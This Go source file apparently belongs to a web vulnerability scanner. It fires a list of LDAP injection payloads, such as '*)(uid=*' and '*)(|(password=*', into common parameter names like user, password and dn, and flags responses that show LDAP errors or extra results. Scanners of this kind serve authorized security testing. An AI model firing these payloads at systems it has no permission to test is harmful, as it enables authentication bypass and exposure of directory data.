package scanner

import (
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"
)

type LDAPResult struct {
	URL      string `json:"url"`
	Param    string `json:"param"`
	Payload  string `json:"payload"`
	Detected bool   `json:"detected"`
	Evidence string `json:"evidence,omitempty"`
}

var ldapParams = []string{
	"user", "username", "uid", "cn", "sn", "mail", "email",
	"domain", "dc", "ou", "filter", "search", "query", "q",
	"name", "id", "bind", "password", "pass",
	"attrib", "attribute", "base", "dn", "rdn",
}

var ldapTests = []struct {
	payload  string
	evidence string
}{
	{"*", "everyone"},
	{"*)(uid=*", "everyone"},
	{"*|(uid=*)", "everyone"},
	{"admin*", "admin"},
	{"admin*)(uid=*", "admin"},
	{"|(uid=*", "everyone"},
	{"*))(|(uid=*", "everyone"},
	{"*)(|(password=*", "password"},
	{"*)(|(cn=*", "common"},
	{"*)(|(sn=*", "surname"},
	{"*)(uid=*))", "everyone"},
	{"*)(|(uid=*))", "everyone"},
	{"admin*)((|(password=*)", "password"},
	{"*))(|(uid=*", "everyone"},
}

func DetectLDAP(target string, timeout int) []LDAPResult {
	var results []LDAPResult
	client := &http.Client{Timeout: time.Duration(timeout) * time.Second}

	for _, param := range ldapParams {
		for _, test := range ldapTests {
			vals := url.Values{}
			vals.Set(param, test.payload)
			testURL := fmt.Sprintf("%s?%s", target, vals.Encode())

			req, err := http.NewRequest("GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := strings.ToLower(string(body[:n]))

			detected := false
			evidence := ""

			if resp.StatusCode == 200 && len(bodyStr) > 0 {
				if test.payload == "*" && strings.Contains(bodyStr, "everyone") {
					continue
				}
				if strings.Contains(bodyStr, "ldap") || strings.Contains(bodyStr, "directory") {
					detected = true
					evidence = "LDAP/directory reference in response"
				}
			}

			if resp.StatusCode == 500 || resp.StatusCode == 400 {
				errTerms := []string{"ldap", "LDAP", "protocol error", "malformed filter",
					"bad search filter", "invalid filter", "object class",
					"LDAPException", "javax.naming", "NamingException",
					"NameNotFoundException", "InvalidNameException",
					"PartialResultException", "ldap_error"}
				for _, term := range errTerms {
					if strings.Contains(bodyStr, strings.ToLower(term)) {
						detected = true
						evidence = fmt.Sprintf("Error-based: %s", term)
						break
					}
				}
			}

			if resp.StatusCode == 200 && test.evidence != "" {
				if strings.Contains(bodyStr, test.evidence) {
					detected = true
					evidence = fmt.Sprintf("LDAP wildcard injection: returned more results than expected")
				}
			}

			if detected {
				results = append(results, LDAPResult{
					URL:      target,
					Param:    param,
					Payload:  test.payload,
					Detected: true,
					Evidence: evidence,
				})
				break
			}
		}
		if len(results) > 0 {
			break
		}
	}

	return results
}
